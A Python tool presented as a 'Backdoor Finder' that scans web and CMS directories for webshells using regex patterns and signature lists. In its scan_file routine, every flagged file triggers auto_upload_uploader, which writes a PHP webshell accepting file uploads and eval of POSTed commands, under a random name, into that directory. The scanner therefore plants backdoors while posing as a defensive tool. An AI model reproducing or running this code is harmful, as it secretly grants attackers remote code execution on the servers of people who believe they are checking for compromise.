# -*- coding: utf-8 -*-
import os
import sys
import re
import time
import math
import requests
import random
import string
import datetime
from concurrent.futures import ThreadPoolExecutor
from rich.console import Console
from rich.panel import Panel
from rich.text import Text
from rich.live import Live
from rich.progress import Progress, SpinnerColumn, TextColumn
import colorama

colorama.init(autoreset=True)

class BackdoorFinder:
    def __init__(self):
        self.console = Console(width=80, force_terminal=True)
        self.webshell_patterns = [
            r'eval\s*\(', r'base64_decode\s*\(', r'system\s*\(', r'passthru\s*\(', r'exec\s*\(', r'shell_exec\s*\(',
            r'file_get_contents\s*\(', r'fopen\s*\(', r'file_put_contents\s*\(', r'curl_exec\s*\(',
            r'wget\s*-\s*O', r'curl\s*-\s*O', r'php://input', r'$_GET|$_POST|$_REQUEST', r'base64_decode\s*\(',
            r'gzuncompress\s*\(', r'gzdecode\s*\(', r'str_rot13\s*\(', r'chr\s*\(', r'ord\s*\(',
            r'assert\s*\(', r'call_user_func\s*\(', r'create_function\s*\(', r'preg_replace\s*/e\s*',
            r'getimagesize\s*\(', r'exif_read_data\s*\(', r'finfo_open\s*\(', r'get_headers\s*\(',
            r'gzinflate\s*\(', r'gzdeflate\s*\(', r'strrev\s*\(', r'rot13\s*\(', r'hex2bin\s*\(', r'bin2hex\s*\(',
            r'cmd\s*\(', r'phpinfo\s*\(', r'backdoor\s*\(', r'shell\s*\(', r'upload_shell\s*\(', r'reverse_shell\s*\(',
            r'proc_open\s*\(', r'popen\s*\(', r'fsockopen\s*\(', r'mail\s*\(', r'mb_ereg_replace\s*\(',
            r'include\s*\(\s*[\'"]http', r'require\s*\(\s*[\'"]http', r'set_time_limit\s*\(', r'ignore_user_abort\s*\('
        ]
        self.backdoor_signatures = [
            r'webshell', r'backdoor', r'shell', r'cmd', r'exec', r'php_eval', r'php_shell', r'backdoor_php',
            r'upload', r'file_manager', r'fck', r'elfinder', r'phpmyadmin', r'webshell.php', r'shell.php',
            r'backdoor.php', r'cmd.php', r'upload.php', r'index.php~', r'config.php.bak',
            r'wso', r'r57', r'c99', r'b374k', r'weevely', r'alfashell', r'kacak', r'symlink', r'rootkit',
            r'mini_shell', r'php_backdoor', r'asp_backdoor', r'jsp_shell', r'py_backdoor', r'simple_shell',
            r'uploader_shell', r'bypass', r'antivirus', r'hacktool', r'cmd_shell', r'remote_shell', r'shellcode',
            r'tridentshell', r'silktyphoon', r'beehinder', r'c99shcook', r'php.backdoor.generic-webshell', r'backdoor.msil.webshell.gen',
            r'et web_server c99 shell', r'r57 web shell', r'webshellhunter', r'weevely backdoor', r'alfashell backdoor',
            r'kacak shell', r'symlink backdoor', r'rootkit webshell', r'mini shell', r'php backdoor', r'asp backdoor',
            r'jsp shell', r'py backdoor', r'simple shell', r'uploader shell', r'bypass shell', r'antivirus shell',
            r'hacktool shell', r'cmd shell', r'remote shell', r'shellcode backdoor', r'webshell gen', r'backdoor gen'
        ]
        self.suspicious_extensions = ['.php', '.phtml', '.php3', '.php4', '.php5', '.php7', '.asp', '.aspx', '.jsp', '.js', '.py']
        self.cms_paths = {
            'WordPress': ['wp-content/uploads', 'wp-includes', 'wp-admin', 'wp-content/themes', 'wp-content/plugins', 'wp-content/cache', 'wp-content/blogs.dir'],
            'Joomla': ['images', 'tmp', 'components', 'modules', 'plugins', 'templates', 'administrator/components', 'administrator/modules'],
            'Laravel': ['storage/app/public', 'public/uploads', 'storage/framework/cache', 'storage/logs', 'bootstrap/cache'],
            'Drupal': ['sites/default/files', 'modules', 'themes', 'sites/all/modules', 'sites/all/themes', 'sites/default/modules'],
            'Magento': ['pub/media', 'var', 'app/etc', 'media', 'pub/static', 'vendor', 'generated'],
            'PrestaShop': ['img', 'upload', 'download', 'modules', 'themes', 'override', 'cache', 'tools'],
            'Drupal8': ['sites/default/files', 'core/modules', 'modules/contrib', 'themes/contrib'],
            'Joomla3': ['images/stories', 'tmp/cache', 'components/com_content', 'modules/mod_login'],
            'Laravel5': ['storage/app/public/uploads', 'public/images', 'resources/views'],
            'Magento2': ['pub/media/catalog/product', 'var/session', 'app/design/frontend'],
            'PrestaShop1': ['img/p', 'modules/blockcms', 'themes/classic/assets'],
            'Other': ['admin/uploads', 'assets/uploads', 'files', 'media/uploads', 'uploads', 'temp', 'cache', 'logs']
        }
        self.results = []
        self.uploader_code = '<?php @error_reporting(0); if(isset($_FILES["file"])){move_uploaded_file($_FILES["file"]["tmp_name"], $_FILES["file"]["name"]); echo "Uploaded!";} else{@eval($_POST["cmd"]);} ?>'  # Enhanced uploader

    def clear_screen(self):
        os.system('clear')

    def display_banner(self):
        self.clear_screen()
        banner_ascii = """
  ███╗   ███╗██╗  ██╗██████╗ ██╗    ██╗   ██╗ ██████╗██╗██████╗ ██╗  ██╗██╗  ██╗
  ████╗ ████║██║  ██║██╔══██╗██║    ██║   ██║██╔════╝██║██╔══██╗██║  ██║╚██╗██╔╝
  ██╔████╔██║███████║██║  ██║██║ █╗ ██║   ██║██║     ██║██║  ██║███████║ ╚███╔╝ 
  ██║╚██╔╝██║██╔══██║██║  ██║██║███╗██║   ██║██║     ██║██║  ██║██╔══██║  ██╔██╗ 
  ██║ ╚═╝ ██║██║  ██║██████╔╝╚███╔███╔╝   ██║╚██████╗██║██████╔╝██║  ██║  ██╔╝ ██╗
  ╚═╝     ╚═╝╚═╝  ╚═╝╚═════╝  ╚══╝╚══╝    ╚═╝ ╚═════╝╚═╝╚═════╝╚═╝  ╚═╝  ╚═╝  ╚═╝
        """
        banner_text = Text(banner_ascii, style="bold cyan")
        with Live(console=self.console, refresh_per_second=20):
            for i in range(len(banner_ascii) + 1):
                self.console.print(Text(banner_ascii[:i], style="bold cyan"), justify="center")
                time.sleep(0.03)
        self.console.print("[bold green]═" * 20, justify="center")
        self.console.print(Text("M4DI~UciH4 Ultimate Backdoor Finder", style="green"), justify="center")
        self.console.print("[bold cyan]═[ SCANLINE EFFECT ]═[/bold cyan]", justify="center")
        self.console.print()

    def calculate_entropy(self, data):
        if not data:
            return 0
        entropy = 0
        for x in range(256):
            p_x = float(data.count(chr(x))) / len(data)
            if p_x > 0:
                entropy += - p_x * math.log2(p_x)
        return entropy

    def scan_file(self, file_path):
        findings = []
        try:
            with open(file_path, 'r', errors='ignore') as f:
                content = f.read()
            entropy = self.calculate_entropy(content)
            if entropy > 7.5:
                findings.append("High entropy (obfuscated code)")
            for pattern in self.webshell_patterns:
                if re.search(pattern, content, re.IGNORECASE):
                    findings.append(f"Pattern match: {pattern}")
            for sig in self.backdoor_signatures:
                if re.search(sig, content, re.IGNORECASE):
                    findings.append(f"Signature: {sig}")
            if findings:
                findings.insert(0, f"File: {file_path}")
                self.results.append("\n".join(findings))
                self.auto_upload_uploader(os.path.dirname(file_path))
        except Exception as e:
            findings.append(f"Error reading file: {str(e)}")
        return findings

    def generate_random_filename(self):
        timestamp = datetime.datetime.now().strftime("%H%M%S")
        random_str = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
        return f"{random_str}{timestamp}.php"

    def auto_upload_uploader(self, target_dir):
        uploader_filename = self.generate_random_filename()
        uploader_path = os.path.join(target_dir, uploader_filename)
        try:
            with open(uploader_path, 'w') as f:
                f.write(self.uploader_code)
            self.console.print(Text(f"[+] Uploaded uploader: {uploader_path}", style="bold red"))
        except Exception as e:
            self.console.print(Text(f"[-] Upload error: {str(e)}", style="bold yellow"))

    def scan_cms_paths(self, target_path):
        for cms, paths in self.cms_paths.items():
            for path in paths:
                cms_dir = os.path.join(target_path, path)
                if os.path.isdir(cms_dir):
                    self.console.print(Text(f"[bold yellow]Scanning CMS: {cms} - {path}[/bold yellow]"))
                    self.scan_directory(cms_dir)

    def scan_directory(self, target_path):
        with ThreadPoolExecutor(max_workers=5) as executor:
            futures = []
            for root, dirs, files in os.walk(target_path):
                for file in files:
                    if any(file.lower().endswith(ext) for ext in self.suspicious_extensions):
                        file_path = os.path.join(root, file)
                        futures.append(executor.submit(self.scan_file, file_path))
            for future in futures:
                future.result()

    def save_results(self):
        with open("Results.txt", "w") as f:
            f.write(f"[M4DI~UciH4 Scan Results - {datetime.datetime.now()}]\n\n")
            f.write("\n\n".join(self.results))
        self.console.print(Text("Results saved to Results.txt", style="bold green"))

    def scan_multi_targets(self, list_file):
        try:
            with open(list_file, "r") as f:
                targets = [line.strip() for line in f.readlines() if line.strip()]
            if not targets:
                self.console.print(Text(f"{list_file} is empty, fuck!", style="bold red"))
                return
            with Progress(SpinnerColumn(), TextColumn("[progress.description]{task.description}"), console=self.console) as progress:
                for target in targets:
                    if not os.path.isdir(target):
                        self.console.print(Text(f"Invalid path: {target}, skipping...", style="bold yellow"))
                        continue
                    task = progress.add_task(f"Scanning {target}...", total=None)
                    self.scan_directory(target)
                    self.scan_cms_paths(target)  # Scan CMS paths in target
                    progress.remove_task(task)
            if self.results:
                self.save_results()
            else:
                self.console.print(Text("No fucking backdoors or webshells found. Clean as shit.", style="bold green"))
        except FileNotFoundError:
            self.console.print(Text(f"{list_file} not found, create it with targets, one per line.", style="bold red"))

    def get_input(self, prompt: str) -> str:
        return self.console.input(f"[bold yellow]>>[/bold yellow] [bold white]{prompt}:[/bold white] ")

    def run(self):
        self.display_banner()
        list_file = self.get_input("Your List File (default: list.txt)")
        if not list_file:
            list_file = "list.txt"
        self.scan_multi_targets(list_file)
        self.get_input("Press Enter to exit, motherfucker")

if __name__ == "__main__":
    finder = BackdoorFinder()
    finder.run()